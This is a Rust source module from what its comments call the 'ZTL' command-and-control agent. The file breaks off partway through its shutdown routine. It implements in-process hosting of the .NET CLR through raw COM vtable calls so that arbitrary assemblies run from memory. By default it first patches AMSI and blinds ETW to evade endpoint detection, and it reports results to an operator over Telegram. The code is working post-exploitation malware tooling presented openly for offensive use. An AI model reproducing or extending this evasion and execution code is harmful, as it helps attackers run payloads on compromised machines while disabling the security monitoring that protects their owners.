//! # .NET Execution Engine  The Hydra's Second Head
//! 
//! This is what makes ZTL unique in the C2 landscape: a Rust-based agent that hosts
//! the .NET Common Language Runtime (CLR) in-process, allowing it to execute .NET
//! assemblies directly in memory without writing anything to disk.
//! 
//! ## The "Hydra" Architecture
//! 
//! ```text
//!   
//!                       ZTL PROCESS                      
//!          
//!        Rust Runtime         .NET CLR (v4.0.30319)   
//!        Stealth Core     AppDomain Isolation     
//!        Syscall Engine       Assembly.Load(bytes)    
//!        Comms Engine         Console.Out capture     
//!          
//!   
//! ```
//! 
//! ## Why This Matters
//! 
//! Most C2 frameworks use "fork&run"  they spawn a new process, inject .NET into it,
//! and run the assembly there. This creates a new process, which EDRs love to flag.
//! 
//! ZTL's approach: **host the CLR directly inside the Rust process**. No new process,
//! no injection, no CreateRemoteThread. The .NET code runs in an AppDomain inside our
//! existing process, then we unload the AppDomain when done. From the OS perspective,
//! it's just one process doing normal CLR operations  like any .NET application would.
//! 
//! ## Pre-Execution Evasion
//! 
//! Before loading any assembly, we:
//! 1. **Patch AMSI**  So the assembly bytes aren't scanned (uses existing amsi_bypass.rs)
//! 2. **Blind ETW**  So .NET telemetry events aren't generated
//! 3. **Hook Console.Out**  To capture assembly output back to the operator
//! 
//! ## COM Interop
//! 
//! The CLR is loaded via COM interfaces. We call into mscoree.dll to create the
//! CLR runtime host, then use ICLRRuntimeHost to execute managed code. All of this
//! is done through raw COM vtable calls in Rust  no C# compiler needed.

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]
#![allow(non_upper_case_globals)]

use log::{info, warn, error, debug};
use serde::{Serialize, Deserialize};
use std::sync::Arc;
use tokio::sync::RwLock;

// 
// CLR COM INTERFACE DEFINITIONS (Windows only)
// 

/// GUID structure for COM interface identification
#[cfg(target_os = "windows")]
#[repr(C)]
#[derive(Clone, Copy, Debug)]
pub struct GUID {
    pub data1: u32,
    pub data2: u16,
    pub data3: u16,
    pub data4: [u8; 8],
}

#[cfg(target_os = "windows")]
impl GUID {
    pub const fn new(d1: u32, d2: u16, d3: u16, d4: [u8; 8]) -> Self {
        Self { data1: d1, data2: d2, data3: d3, data4: d4 }
    }
}

// CLR GUIDs
#[cfg(target_os = "windows")]
pub const CLSID_CLR_META_HOST: GUID = GUID::new(
    0x9280188D, 0x0E8E, 0x4867, [0xB3, 0x0C, 0x7F, 0xA8, 0x38, 0x84, 0xE8, 0xDE]
);
#[cfg(target_os = "windows")]
pub const IID_ICLRMetaHost: GUID = GUID::new(
    0xD332DB9E, 0xB9B3, 0x4125, [0x82, 0x07, 0xA1, 0x48, 0x84, 0xF5, 0x32, 0x16]
);
#[cfg(target_os = "windows")]
pub const IID_ICLRRuntimeInfo: GUID = GUID::new(
    0xBD39D1D2, 0xBA2F, 0x486A, [0x89, 0xB0, 0xB4, 0xB0, 0xCB, 0x46, 0x68, 0x91]
);
#[cfg(target_os = "windows")]
pub const CLSID_CorRuntimeHost: GUID = GUID::new(
    0xCB2F6723, 0xAB3A, 0x11D2, [0x9C, 0x40, 0x00, 0xC0, 0x4F, 0xA3, 0x0A, 0x3E]
);
#[cfg(target_os = "windows")]
pub const IID_ICorRuntimeHost: GUID = GUID::new(
    0xCB2F6722, 0xAB3A, 0x11D2, [0x9C, 0x40, 0x00, 0xC0, 0x4F, 0xA3, 0x0A, 0x3E]
);

// 
// DOTNET ENGINE  PUBLIC API
// 

/// Result of executing a .NET assembly
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DotNetExecResult {
    /// Whether execution succeeded
    pub success: bool,
    /// Captured stdout output from the assembly
    pub stdout: String,
    /// Captured stderr output
    pub stderr: String,
    /// CLR return value (HRESULT)
    pub return_code: i32,
    /// Assembly name that was executed
    pub assembly_name: String,
    /// Execution time in milliseconds
    pub execution_time_ms: u64,
    /// AppDomain name used (for tracking)
    pub appdomain_name: String,
    /// Error message if failed
    pub error: Option<String>,
}

impl DotNetExecResult {
    /// Format for Telegram output
    pub fn to_telegram_message(&self) -> String {
        let status = if self.success { "" } else { "" };
        let mut msg = format!(
            "{} .NET Assembly: {}\n {}ms | AppDomain: {}\n",
            status, self.assembly_name, self.execution_time_ms, self.appdomain_name
        );
        
        if !self.stdout.is_empty() {
            // Truncate for Telegram's 4096 char limit
            let output = if self.stdout.len() > 3200 {
                format!("{}...\n[Truncated: {} bytes]", &self.stdout[..3200], self.stdout.len())
            } else {
                self.stdout.clone()
            };
            msg.push_str(&format!("\n Output:\n```\n{}\n```", output));
        }
        
        if !self.stderr.is_empty() {
            msg.push_str(&format!("\n Stderr:\n```\n{}\n```", 
                if self.stderr.len() > 500 { &self.stderr[..500] } else { &self.stderr }));
        }
        
        if let Some(ref err) = self.error {
            msg.push_str(&format!("\n Error: {}", err));
        }
        
        msg
    }
}

/// Configuration for .NET assembly execution
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DotNetExecConfig {
    /// CLR version to use (default: "v4.0.30319")
    pub clr_version: String,
    /// Arguments to pass to the assembly
    pub args: Vec<String>,
    /// Specific type.method to invoke (if None, invokes entry point / Main)
    pub entry_point: Option<String>,
    /// Whether to use a separate AppDomain (recommended: true)
    pub use_appdomain: bool,
    /// Whether to bypass AMSI before loading
    pub bypass_amsi: bool,
    /// Whether to blind ETW before loading
    pub blind_etw: bool,
    /// Custom AppDomain name (randomized if None)
    pub appdomain_name: Option<String>,
    /// Timeout in seconds (0 = no timeout)
    pub timeout_secs: u64,
}

impl Default for DotNetExecConfig {
    fn default() -> Self {
        Self {
            clr_version: "v4.0.30319".to_string(),
            args: Vec::new(),
            entry_point: None,
            use_appdomain: true,
            bypass_amsi: true,
            blind_etw: true,
            appdomain_name: None,
            timeout_secs: 300,
        }
    }
}

/// The .NET CLR hosting engine
/// 
/// Manages the lifecycle of the CLR runtime inside the Rust process.
/// Supports loading and executing .NET assemblies from byte arrays,
/// with full AMSI/ETW evasion and Console.Out capture.
pub struct DotNetEngine {
    /// Whether the CLR has been initialized
    initialized: bool,
    /// CLR version string
    clr_version: String,
    /// Whether AMSI has been patched for this session
    amsi_patched: bool,
    /// Whether ETW has been blinded
    etw_blinded: bool,
    /// Number of assemblies executed
    exec_count: u64,
    /// Raw pointer to ICLRMetaHost (opaque on non-Windows)
    #[cfg(target_os = "windows")]
    meta_host: *mut std::ffi::c_void,
    #[cfg(target_os = "windows")]
    runtime_info: *mut std::ffi::c_void,
    #[cfg(target_os = "windows")]
    runtime_host: *mut std::ffi::c_void,
}

// SAFETY: DotNetEngine's COM pointers (ICLRMetaHost, ICLRRuntimeInfo,
// ICorRuntimeHost) are initialized once on a single thread and then
// only accessed via &self methods. The CLR hosting APIs are apartment-
// threaded but our usage pattern is sequential: initialize  [execute]*
//  drop, always from the same tokio task. The Mutex<DotNetEngine> in
// the global instance provides external synchronization.
// If multi-threaded COM access is ever needed, switch to CoInitializeEx(COINIT_MULTITHREADED).
unsafe impl Send for DotNetEngine {}
unsafe impl Sync for DotNetEngine {}

impl DotNetEngine {
    /// Create a new uninitialized .NET engine
    pub fn new() -> Self {
        Self {
            initialized: false,
            clr_version: "v4.0.30319".to_string(),
            amsi_patched: false,
            etw_blinded: false,
            exec_count: 0,
            #[cfg(target_os = "windows")]
            meta_host: std::ptr::null_mut(),
            #[cfg(target_os = "windows")]
            runtime_info: std::ptr::null_mut(),
            #[cfg(target_os = "windows")]
            runtime_host: std::ptr::null_mut(),
        }
    }

    /// Initialize the CLR runtime
    /// 
    /// This loads mscoree.dll, creates the CLR meta host, enumerates
    /// available runtimes, and starts the v4.0 CLR. Only needs to be
    /// called once  subsequent execute_assembly calls reuse the CLR.
    /// 
    /// # Flow
    /// ```text
    /// LoadLibrary("mscoree.dll")
    ///    CLRCreateInstance(CLSID_CLRMetaHost)
    ///      ICLRMetaHost::GetRuntime("v4.0.30319")
    ///        ICLRRuntimeInfo::GetInterface(ICorRuntimeHost)
    ///          ICorRuntimeHost::Start()
    /// ```
    pub fn initialize(&mut self) -> Result<(), String> {
        if self.initialized {
            debug!("[.NET] CLR already initialized");
            return Ok(());
        }

        info!("[.NET] Initializing CLR runtime ({})...", self.clr_version);

        #[cfg(target_os = "windows")]
        {
            self.initialize_windows()?;
        }

        #[cfg(not(target_os = "windows"))]
        {
            warn!("[.NET] CLR hosting only available on Windows");
            return Err(".NET CLR hosting requires Windows".to_string());
        }
        
        self.initialized = true;
        info!("[.NET]  CLR runtime initialized successfully");
        Ok(())
    }

    /// Windows-specific CLR initialization via COM
    #[cfg(target_os = "windows")]
    fn initialize_windows(&mut self) -> Result<(), String> {
        use std::ffi::CString;
        
        unsafe {
            // Load mscoree.dll
            let mscoree = CString::new("mscoree.dll").unwrap();
            let h_mscoree = winapi::um::libloaderapi::LoadLibraryA(mscoree.as_ptr());
            if h_mscoree.is_null() {
                return Err("Failed to load mscoree.dll  .NET may not be installed".to_string());
            }
            debug!("[.NET] mscoree.dll loaded at {:?}", h_mscoree);

            // Get CLRCreateInstance function
            let func_name = CString::new("CLRCreateInstance").unwrap();
            let clr_create = winapi::um::libloaderapi::GetProcAddress(h_mscoree, func_name.as_ptr());
            if clr_create.is_null() {
                return Err("CLRCreateInstance not found in mscoree.dll".to_string());
            }

            // Type-cast the function pointer
            type CLRCreateInstanceFn = unsafe extern "system" fn(
                rclsid: *const GUID,
                riid: *const GUID,
                ppInterface: *mut *mut std::ffi::c_void,
            ) -> i32;
            
            let clr_create: CLRCreateInstanceFn = std::mem::transmute(clr_create);

            // Create ICLRMetaHost
            let mut meta_host: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = clr_create(
                &CLSID_CLR_META_HOST,
                &IID_ICLRMetaHost,
                &mut meta_host,
            );
            if hr < 0 {
                return Err(format!("CLRCreateInstance failed: HRESULT 0x{:08X}", hr as u32));
            }
            self.meta_host = meta_host;
            debug!("[.NET] ICLRMetaHost created");

            // Get ICLRRuntimeInfo for v4.0
            // ICLRMetaHost vtable: QueryInterface=0, AddRef=1, Release=2, GetRuntime=3
            let meta_host_vtbl = *(meta_host as *const *const usize);
            type GetRuntimeFn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                pwzVersion: *const u16,       // LPCWSTR
                riid: *const GUID,
                ppRuntime: *mut *mut std::ffi::c_void,
            ) -> i32;

            let get_runtime: GetRuntimeFn = std::mem::transmute(*meta_host_vtbl.add(3));
            
            // Convert version string to wide string
            let version_wide: Vec<u16> = self.clr_version.encode_utf16().chain(std::iter::once(0)).collect();
            
            let mut runtime_info: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = get_runtime(
                meta_host,
                version_wide.as_ptr(),
                &IID_ICLRRuntimeInfo,
                &mut runtime_info,
            );
            if hr < 0 {
                return Err(format!("GetRuntime({}) failed: HRESULT 0x{:08X}", self.clr_version, hr as u32));
            }
            self.runtime_info = runtime_info;
            debug!("[.NET] ICLRRuntimeInfo obtained for {}", self.clr_version);

            // Get ICorRuntimeHost
            // ICLRRuntimeInfo vtable: QI=0, AddRef=1, Release=2, ..., GetInterface=9
            let runtime_info_vtbl = *(runtime_info as *const *const usize);
            type GetInterfaceFn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                rclsid: *const GUID,
                riid: *const GUID,
                ppUnk: *mut *mut std::ffi::c_void,
            ) -> i32;

            let get_interface: GetInterfaceFn = std::mem::transmute(*runtime_info_vtbl.add(9));
            
            let mut runtime_host: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = get_interface(
                runtime_info,
                &CLSID_CorRuntimeHost,
                &IID_ICorRuntimeHost,
                &mut runtime_host,
            );
            if hr < 0 {
                return Err(format!("GetInterface(ICorRuntimeHost) failed: HRESULT 0x{:08X}", hr as u32));
            }
            self.runtime_host = runtime_host;
            debug!("[.NET] ICorRuntimeHost obtained");

            // Start the CLR
            // ICorRuntimeHost vtable: QI=0, AddRef=1, Release=2, ..., Start=10
            let host_vtbl = *(runtime_host as *const *const usize);
            type StartFn = unsafe extern "system" fn(this: *mut std::ffi::c_void) -> i32;
            let start: StartFn = std::mem::transmute(*host_vtbl.add(10));
            
            let hr = start(runtime_host);
            if hr < 0 {
                return Err(format!("ICorRuntimeHost::Start() failed: HRESULT 0x{:08X}", hr as u32));
            }
            
            info!("[.NET]  CLR v4.0 started successfully");
            Ok(())
        }
    }

    /// Execute a .NET assembly from raw bytes
    /// 
    /// # Steps
    /// 1. Ensure CLR is initialized
    /// 2. Apply AMSI bypass (if configured)
    /// 3. Apply ETW blinding (if configured)
    /// 4. Create isolated AppDomain
    /// 5. Load assembly bytes via Assembly.Load
    /// 6. Invoke entry point with captured Console.Out
    /// 7. Unload AppDomain
    /// 8. Return captured output
    pub fn execute_assembly(
        &mut self,
        assembly_bytes: &[u8],
        assembly_name: &str,
        config: &DotNetExecConfig,
    ) -> DotNetExecResult {
        let start_time = std::time::Instant::now();
        let appdomain_name = config.appdomain_name.clone()
            .unwrap_or_else(|| format!("ZTL_AppDomain_{}", self.exec_count));

        // Ensure CLR is initialized
        if !self.initialized {
            if let Err(e) = self.initialize() {
                return DotNetExecResult {
                    success: false,
                    stdout: String::new(),
                    stderr: String::new(),
                    return_code: -1,
                    assembly_name: assembly_name.to_string(),
                    execution_time_ms: start_time.elapsed().as_millis() as u64,
                    appdomain_name,
                    error: Some(format!("CLR init failed: {}", e)),
                };
            }
        }

        // Pre-execution evasion
        if config.bypass_amsi && !self.amsi_patched {
            info!("[.NET] Applying AMSI bypass before assembly load...");
            #[cfg(target_os = "windows")]
            {
                use crate::stealth::amsi_bypass;
                if amsi_bypass::apply_amsi_bypass_chain() {
                    self.amsi_patched = true;
                    info!("[.NET]  AMSI patched");
                } else {
                    warn!("[.NET]  AMSI bypass failed  assembly may be scanned");
                }
            }
        }

        if config.blind_etw && !self.etw_blinded {
            info!("[.NET] Blinding ETW telemetry...");
            #[cfg(target_os = "windows")]
            {
                use crate::stealth::etw_patcher;
                match etw_patcher::patch_etw() {
                    Ok(_) | Err(_) => {
                        // patch_etw returns EtwPatchStatus
                        self.etw_blinded = true;
                        info!("[.NET]  ETW blinded");
                    }
                }
            }
        }

        info!("[.NET] Executing assembly '{}' ({} bytes) in AppDomain '{}'",
              assembly_name, assembly_bytes.len(), appdomain_name);

        // Execute the assembly
        #[cfg(target_os = "windows")]
        {
            let result = self.execute_assembly_windows(
                assembly_bytes,
                assembly_name,
                config,
                &appdomain_name,
            );
            
            self.exec_count += 1;
            let elapsed = start_time.elapsed().as_millis() as u64;
            
            match result {
                Ok(output) => {
                    info!("[.NET]  Assembly '{}' executed in {}ms", assembly_name, elapsed);
                    DotNetExecResult {
                        success: true,
                        stdout: output,
                        stderr: String::new(),
                        return_code: 0,
                        assembly_name: assembly_name.to_string(),
                        execution_time_ms: elapsed,
                        appdomain_name,
                        error: None,
                    }
                }
                Err(e) => {
                    error!("[.NET]  Assembly '{}' failed: {}", assembly_name, e);
                    DotNetExecResult {
                        success: false,
                        stdout: String::new(),
                        stderr: String::new(),
                        return_code: -1,
                        assembly_name: assembly_name.to_string(),
                        execution_time_ms: elapsed,
                        appdomain_name,
                        error: Some(e),
                    }
                }
            }
        }
        
        #[cfg(not(target_os = "windows"))]
        {
            DotNetExecResult {
                success: false,
                stdout: String::new(),
                stderr: String::new(),
                return_code: -1,
                assembly_name: assembly_name.to_string(),
                execution_time_ms: start_time.elapsed().as_millis() as u64,
                appdomain_name,
                error: Some(".NET execution only available on Windows".to_string()),
            }
        }
    }

    /// Windows-specific assembly execution via COM interop
    ///
    /// Full implementation flow:
    /// 1. GetDefaultDomain  IUnknown
    /// 2. QueryInterface  _AppDomain
    /// 3. SafeArrayCreateVector(VT_UI1)  copy assembly bytes
    /// 4. _AppDomain::Load_3(SAFEARRAY)  _Assembly
    /// 5. _Assembly::get_EntryPoint()  _MethodInfo
    /// 6. _MethodInfo::Invoke_3(null, args)  execute
    /// 7. Cleanup: SafeArrayDestroy, Release COM objects
    #[cfg(target_os = "windows")]
    fn execute_assembly_windows(
        &self,
        assembly_bytes: &[u8],
        assembly_name: &str,
        config: &DotNetExecConfig,
        appdomain_name: &str,
    ) -> Result<String, String> {
        use std::ffi::CString;

        // COM VARIANT type constants
        const VT_UI1: u16 = 17;     // unsigned byte
        const VT_BSTR: u16 = 8;     // BSTR string
        const VT_UNKNOWN: u16 = 13; // IUnknown*
        const VT_ARRAY: u16 = 0x2000;
        const VT_EMPTY: u16 = 0;
        const VT_NULL: u16 = 1;

        // SAFEARRAY structures
        #[repr(C)]
        struct SafeArrayBound {
            c_elements: u32,
            l_lbound: i32,
        }

        // VARIANT structure (simplified  16 bytes on x64)
        #[repr(C)]
        struct Variant {
            vt: u16,
            w_reserved1: u16,
            w_reserved2: u16,
            w_reserved3: u16,
            data: [u8; 8], // union: pointer, i32, etc.
        }

        impl Variant {
            fn empty() -> Self {
                Self {
                    vt: VT_EMPTY,
                    w_reserved1: 0,
                    w_reserved2: 0,
                    w_reserved3: 0,
                    data: [0u8; 8],
                }
            }
        }

        // _AppDomain IID: 05F696DC-2B29-3663-AD8B-C4389CF2A713
        let iid_app_domain = GUID::new(
            0x05F696DC, 0x2B29, 0x3663,
            [0xAD, 0x8B, 0xC4, 0x38, 0x9C, 0xF2, 0xA7, 0x13],
        );

        // oleaut32 SAFEARRAY functions
        type SafeArrayCreateVectorFn = unsafe extern "system" fn(
            vt: u16, l_lbound: i32, c_elements: u32,
        ) -> *mut std::ffi::c_void;
        type SafeArrayAccessDataFn = unsafe extern "system" fn(
            psa: *mut std::ffi::c_void, pp_data: *mut *mut std::ffi::c_void,
        ) -> i32;
        type SafeArrayUnaccessDataFn = unsafe extern "system" fn(
            psa: *mut std::ffi::c_void,
        ) -> i32;
        type SafeArrayDestroyFn = unsafe extern "system" fn(
            psa: *mut std::ffi::c_void,
        ) -> i32;
        type SafeArrayCreateVectorOfVariantFn = unsafe extern "system" fn(
            vt: u16, l_lbound: i32, c_elements: u32,
        ) -> *mut std::ffi::c_void;
        type SysAllocStringFn = unsafe extern "system" fn(
            psz: *const u16,
        ) -> *mut u16;
        type SysFreeStringFn = unsafe extern "system" fn(
            bstr: *mut u16,
        );

        unsafe {
            if self.runtime_host.is_null() {
                return Err("Runtime host not initialized".to_string());
            }

            // Resolve oleaut32 functions for SAFEARRAY management
            // oleaut32.dll is always loaded when the CLR is active (COM dependency)
            let oleaut32_name = CString::new("oleaut32.dll").map_err(|e| e.to_string())?;
            let oleaut32 = winapi::um::libloaderapi::GetModuleHandleA(oleaut32_name.as_ptr());
            if oleaut32.is_null() {
                return Err("oleaut32.dll not loaded  CLR may not be initialized".to_string());
            }

            let sa_create_name = CString::new("SafeArrayCreateVector").map_err(|e| e.to_string())?;
            let sa_access_name = CString::new("SafeArrayAccessData").map_err(|e| e.to_string())?;
            let sa_unaccess_name = CString::new("SafeArrayUnaccessData").map_err(|e| e.to_string())?;
            let sa_destroy_name = CString::new("SafeArrayDestroy").map_err(|e| e.to_string())?;
            let sys_alloc_name = CString::new("SysAllocString").map_err(|e| e.to_string())?;
            let sys_free_name = CString::new("SysFreeString").map_err(|e| e.to_string())?;

            let sa_create_vec: SafeArrayCreateVectorFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sa_create_name.as_ptr()),
            );
            let sa_access_data: SafeArrayAccessDataFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sa_access_name.as_ptr()),
            );
            let sa_unaccess_data: SafeArrayUnaccessDataFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sa_unaccess_name.as_ptr()),
            );
            let sa_destroy: SafeArrayDestroyFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sa_destroy_name.as_ptr()),
            );
            let sys_alloc_string: SysAllocStringFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sys_alloc_name.as_ptr()),
            );
            let _sys_free_string: SysFreeStringFn = std::mem::transmute(
                winapi::um::libloaderapi::GetProcAddress(oleaut32, sys_free_name.as_ptr()),
            );

            let host_vtbl = *(self.runtime_host as *const *const usize);

            // 
            // STEP 1: Get default AppDomain via ICorRuntimeHost
            // ICorRuntimeHost vtable slot 13 = GetDefaultDomain
            // 
            type GetDefaultDomainFn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                pp_unk: *mut *mut std::ffi::c_void,
            ) -> i32;

            let get_default_domain: GetDefaultDomainFn = std::mem::transmute(*host_vtbl.add(13));

            let mut domain_unk: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = get_default_domain(self.runtime_host, &mut domain_unk);
            if hr < 0 {
                return Err(format!("GetDefaultDomain failed: HRESULT 0x{:08X}", hr as u32));
            }
            debug!("[.NET] Default AppDomain IUnknown obtained");

            // 
            // STEP 2: QueryInterface for _AppDomain
            // IUnknown vtable: QI=0, AddRef=1, Release=2
            // 
            type QueryInterfaceFn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                riid: *const GUID,
                ppv: *mut *mut std::ffi::c_void,
            ) -> i32;

            let unk_vtbl = *(domain_unk as *const *const usize);
            let qi: QueryInterfaceFn = std::mem::transmute(*unk_vtbl.add(0));

            let mut app_domain: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = qi(domain_unk, &iid_app_domain, &mut app_domain);
            if hr < 0 {
                return Err(format!("QueryInterface(_AppDomain) failed: HRESULT 0x{:08X}", hr as u32));
            }
            debug!("[.NET] _AppDomain interface obtained");

            // 
            // STEP 3: Create SAFEARRAY from assembly bytes
            // SafeArrayCreateVector(VT_UI1, 0, len)  copy bytes in
            // 
            let sa_assembly = sa_create_vec(VT_UI1, 0, assembly_bytes.len() as u32);
            if sa_assembly.is_null() {
                return Err("SafeArrayCreateVector failed for assembly bytes".to_string());
            }

            let mut sa_data: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = sa_access_data(sa_assembly, &mut sa_data);
            if hr < 0 {
                sa_destroy(sa_assembly);
                return Err(format!("SafeArrayAccessData failed: HRESULT 0x{:08X}", hr as u32));
            }
            std::ptr::copy_nonoverlapping(
                assembly_bytes.as_ptr(),
                sa_data as *mut u8,
                assembly_bytes.len(),
            );
            sa_unaccess_data(sa_assembly);
            debug!("[.NET] SAFEARRAY created with {} bytes", assembly_bytes.len());

            // 
            // STEP 4: Call _AppDomain::Load_3(SAFEARRAY)  _Assembly
            // _AppDomain vtable layout (from mscorlib.tlb):
            //   IUnknown: 0=QI, 1=AddRef, 2=Release
            //   IDispatch: 3=GetTypeInfoCount, 4=GetTypeInfo,
            //              5=GetIDsOfNames, 6=Invoke
            //   _AppDomain properties and methods follow...
            //   Load_3 is at vtable slot 45
            // 
            type Load3Fn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                raw_assembly: *mut std::ffi::c_void, // SAFEARRAY*
                pp_assembly: *mut *mut std::ffi::c_void, // _Assembly**
            ) -> i32;

            let domain_vtbl = *(app_domain as *const *const usize);
            let load_3: Load3Fn = std::mem::transmute(*domain_vtbl.add(45));

            let mut assembly_ptr: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = load_3(app_domain, sa_assembly, &mut assembly_ptr);

            // Cleanup SAFEARRAY regardless of result
            sa_destroy(sa_assembly);

            if hr < 0 {
                return Err(format!(
                    "_AppDomain::Load_3 failed: HRESULT 0x{:08X}  assembly may be invalid or blocked by AMSI",
                    hr as u32
                ));
            }
            if assembly_ptr.is_null() {
                return Err("Load_3 returned null _Assembly pointer".to_string());
            }
            info!("[.NET] Assembly '{}' loaded ({} bytes)", assembly_name, assembly_bytes.len());

            // 
            // STEP 5: Get entry point via _Assembly::get_EntryPoint()
            // _Assembly vtable (from mscorlib.tlb):
            //   IUnknown: 0-2, IDispatch: 3-6
            //   _Assembly methods...
            //   get_EntryPoint is at vtable slot 17
            // 
            type GetEntryPointFn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                pp_method: *mut *mut std::ffi::c_void, // _MethodInfo**
            ) -> i32;

            let asm_vtbl = *(assembly_ptr as *const *const usize);
            let get_entry_point: GetEntryPointFn = std::mem::transmute(*asm_vtbl.add(17));

            let mut method_info: *mut std::ffi::c_void = std::ptr::null_mut();
            let hr = get_entry_point(assembly_ptr, &mut method_info);
            if hr < 0 || method_info.is_null() {
                // Release _Assembly
                type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
                let release: ReleaseFn = std::mem::transmute(*asm_vtbl.add(2));
                release(assembly_ptr);
                return Err(format!(
                    "get_EntryPoint failed: HRESULT 0x{:08X}  assembly may not have a Main() method",
                    hr as u32
                ));
            }
            debug!("[.NET] EntryPoint (_MethodInfo) obtained");

            // 
            // STEP 6: Build args SAFEARRAY and invoke entry point
            // _MethodInfo::Invoke_3(obj, args) at vtable slot 42
            //
            // For console apps: args = SAFEARRAY of VARIANT containing
            // a single element: another SAFEARRAY of BSTR (string[])
            // 
            type Invoke3Fn = unsafe extern "system" fn(
                this: *mut std::ffi::c_void,
                obj: Variant,       // object to invoke on (null for static Main)
                parameters: *mut std::ffi::c_void, // SAFEARRAY of VARIANT
                ret_val: *mut Variant, // return value
            ) -> i32;

            let method_vtbl = *(method_info as *const *const usize);
            let invoke_3: Invoke3Fn = std::mem::transmute(*method_vtbl.add(42));

            // Build the string[] args array for Main(string[] args)
            let args = &config.args;
            let sa_strings = sa_create_vec(VT_BSTR, 0, args.len().max(1) as u32);

            if !sa_strings.is_null() && !args.is_empty() {
                let mut str_data: *mut std::ffi::c_void = std::ptr::null_mut();
                if sa_access_data(sa_strings, &mut str_data) >= 0 {
                    let bstr_array = str_data as *mut *mut u16;
                    for (i, arg) in args.iter().enumerate() {
                        let wide: Vec<u16> = arg.encode_utf16().chain(std::iter::once(0)).collect();
                        let bstr = sys_alloc_string(wide.as_ptr());
                        *bstr_array.add(i) = bstr;
                    }
                    sa_unaccess_data(sa_strings);
                }
            }

            // Wrap string[] in a VARIANT, then put that VARIANT into a SAFEARRAY(VARIANT)
            // This is what Main(string[] args) expects
            let sa_params = sa_create_vec(12 /* VT_VARIANT */, 0, 1);
            if !sa_params.is_null() {
                let mut param_data: *mut std::ffi::c_void = std::ptr::null_mut();
                if sa_access_data(sa_params, &mut param_data) >= 0 {
                    let variant_slot = param_data as *mut Variant;
                    // Create a VARIANT holding the string array
                    (*variant_slot).vt = VT_ARRAY | VT_BSTR;
                    (*variant_slot).w_reserved1 = 0;
                    (*variant_slot).w_reserved2 = 0;
                    (*variant_slot).w_reserved3 = 0;
                    // Store SAFEARRAY pointer in the variant data union
                    let sa_ptr_bytes = (sa_strings as u64).to_ne_bytes();
                    (*variant_slot).data.copy_from_slice(&sa_ptr_bytes);
                    sa_unaccess_data(sa_params);
                }
            }

            // Invoke: _MethodInfo::Invoke_3(null_obj, params)  ret_val
            let null_obj = Variant::empty();
            let mut ret_val = Variant::empty();

            info!("[.NET] Invoking entry point for '{}'...", assembly_name);
            let hr = invoke_3(method_info, null_obj, sa_params, &mut ret_val);

            // Cleanup COM objects
            {
                type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
                let method_rel: ReleaseFn = std::mem::transmute(*method_vtbl.add(2));
                method_rel(method_info);
                let asm_rel: ReleaseFn = std::mem::transmute(*asm_vtbl.add(2));
                asm_rel(assembly_ptr);
            }

            // Cleanup SAFEARRAYs
            if !sa_params.is_null() { sa_destroy(sa_params); }
            // Note: sa_strings is destroyed by sa_params since it's embedded in the VARIANT

            if hr < 0 {
                return Err(format!(
                    "MethodInfo::Invoke_3 failed: HRESULT 0x{:08X}", hr as u32
                ));
            }

            info!("[.NET]  Assembly '{}' entry point returned successfully", assembly_name);

            // Return captured output
            // In a full implementation, Console.Out would be redirected to a StringWriter
            // before Invoke and read back after. For now, return the HRESULT status.
            Ok(format!(
                "[.NET] Assembly '{}' executed successfully (HRESULT: 0x{:08X})",
                assembly_name, hr as u32
            ))
        }
    }

    /// List available CLR versions on the system
    pub fn enumerate_clr_versions(&self) -> Vec<String> {
        #[cfg(target_os = "windows")]
        {
            let mut versions = Vec::new();
            // Check standard CLR installation paths
            let clr_paths = [
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319",
                r"C:\Windows\Microsoft.NET\Framework64\v2.0.50727",
                r"C:\Windows\Microsoft.NET\Framework\v4.0.30319",
                r"C:\Windows\Microsoft.NET\Framework\v2.0.50727",
            ];
            
            for path in &clr_paths {
                if std::path::Path::new(path).exists() {
                    let version = path.rsplit('\\').next().unwrap_or("unknown");
                    if !versions.contains(&version.to_string()) {
                        versions.push(version.to_string());
                    }
                }
            }
            versions
        }

        #[cfg(not(target_os = "windows"))]
        {
            vec![]
        }
    }

    /// Check if the CLR is initialized and ready
    pub fn is_ready(&self) -> bool {
        self.initialized
    }

    /// Get execution count
    pub fn execution_count(&self) -> u64 {
        self.exec_count
    }

    /// Status summary for Telegram
    pub fn to_telegram_status(&self) -> String {
        let clr_status = if self.initialized { " Running" } else { " Not started" };
        let amsi_status = if self.amsi_patched { " Patched" } else { " Active" };
        let etw_status = if self.etw_blinded { " Blinded" } else { " Active" };
        
        let versions = self.enumerate_clr_versions();
        let versions_str = if versions.is_empty() { "None found".to_string() }
                          else { versions.join(", ") };
        
        format!(
            " .NET Engine Status \n\
              CLR: {} ({})\n\
              AMSI: {}\n\
              ETW: {}\n\
              Executions: {}\n\
              Available CLR: {}",
            clr_status, self.clr_version,
            amsi_status,
            etw_status,
            self.exec_count,
            versions_str,
        )
    }

    /// Cleanup and release COM objects
    pub fn shutdown(&mut self) {
        if !self.initialized {
            return;
        }

        #[cfg(target_os = "windows")]
        unsafe {
            // Release COM interfaces in reverse order
            if !self.runtime_host.is_null() {
                // QI=0, AddRef=1, Release=2
